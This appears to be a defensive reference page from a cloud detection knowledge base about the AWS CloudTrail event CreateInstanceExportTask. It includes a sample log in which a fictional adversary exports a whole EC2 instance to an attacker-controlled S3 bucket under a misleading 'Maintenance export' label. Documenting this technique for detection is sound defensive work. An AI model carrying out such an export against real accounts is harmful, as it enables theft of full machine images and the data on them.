---
title: CreateInstanceExportTask
description: Exports an EC2 instance as a virtual machine image to an S3 bucket in a format such
  as OVF or VMDK.
tactics:
  - exfiltration
  - collection
techniques:
  - T1537
  - T1530
csp: AWS
service: AWS - EC2
tags: ["AWS", "EC2"]
---

### Event

Exports an EC2 instance as a virtual machine image to an S3 bucket in a format such as OVF or VMDK.

### Security Context

- Accessing cloud storage objects can expose sensitive data including backups, configuration files, application data, and customer information.
- Transferring data to external cloud accounts or regions can bypass network-based data loss prevention controls and exfiltrate large volumes of data.

### Log Source

CloudTrail

### Sample Event

**Adversarial.** Draco exports a running OCCAMY pipeline EC2 instance to the **adversary-controlled** S3 bucket `draco-exfil-bucket-666` (in account `555666661337`). The export produces an OVA file that contains a complete VMware-importable VM image — root and data disks plus instance metadata. AWS will write the OVA into the destination bucket if the bucket policy explicitly allows the `vmie.amazonaws.com` service principal. This sample assumes the bucket policy was already set up by the adversary in advance.

```json
{
  "eventVersion": "1.09",
  "userIdentity": {
    "type": "IAMUser",
    "principalId": "AIDADRAC0MALF0YBADGY",
    "arn": "arn:aws:iam::555123456789:user/draco",
    "accountId": "555123456789",
    "accessKeyId": "ASIADRAC0MALF0YEXAMP5",
    "userName": "draco",
    "sessionContext": {
      "attributes": {
        "creationDate": "2026-04-15T18:51:02Z",
        "mfaAuthenticated": "false"
      }
    }
  },
  "eventTime": "2026-04-15T22:55:43Z",
  "eventSource": "ec2.amazonaws.com",
  "eventName": "CreateInstanceExportTask",
  "awsRegion": "us-east-1",
  "sourceIPAddress": "203.0.113.66",
  "userAgent": "aws-cli/1.18.147 Python/3.7.10 Linux/5.4.0-1045-aws botocore/1.18.6",
  "requestParameters": {
    "description": "Maintenance export",
    "instanceId": "i-0occamy0000000001",
    "targetEnvironment": "vmware",
    "exportToS3": {
      "diskImageFormat": "VMDK",
      "containerFormat": "ova",
      "s3Bucket": "draco-exfil-bucket-666",
      "s3Prefix": "exports/"
    }
  },
  "responseElements": {
    "requestId": "90000000-0000-4000-8000-000010001010",
    "exportTask": {
      "exportTaskId": "export-i-0666exfiltask66",
      "description": "Maintenance export",
      "state": "active",
      "statusMessage": "Running",
      "instanceExport": {
        "instanceId": "i-0occamy0000000001",
        "targetEnvironment": "vmware"
      },
      "exportToS3": {
        "diskImageFormat": "VMDK",
        "containerFormat": "ova",
        "s3Bucket": "draco-exfil-bucket-666",
        "s3Key": "exports/export-i-0666exfiltask66.ova"
      }
    }
  },
  "requestID": "90000000-0000-4000-8000-000010001010",
  "eventID": "90000000-0000-4000-8000-000010001011",
  "readOnly": false,
  "eventType": "AwsApiCall",
  "managementEvent": true,
  "recipientAccountId": "555123456789",
  "eventCategory": "Management",
  "tlsDetails": {
    "tlsVersion": "TLSv1.3",
    "cipherSuite": "TLS_AES_128_GCM_SHA256",
    "clientProvidedHostHeader": "ec2.us-east-1.amazonaws.com"
  }
}
```
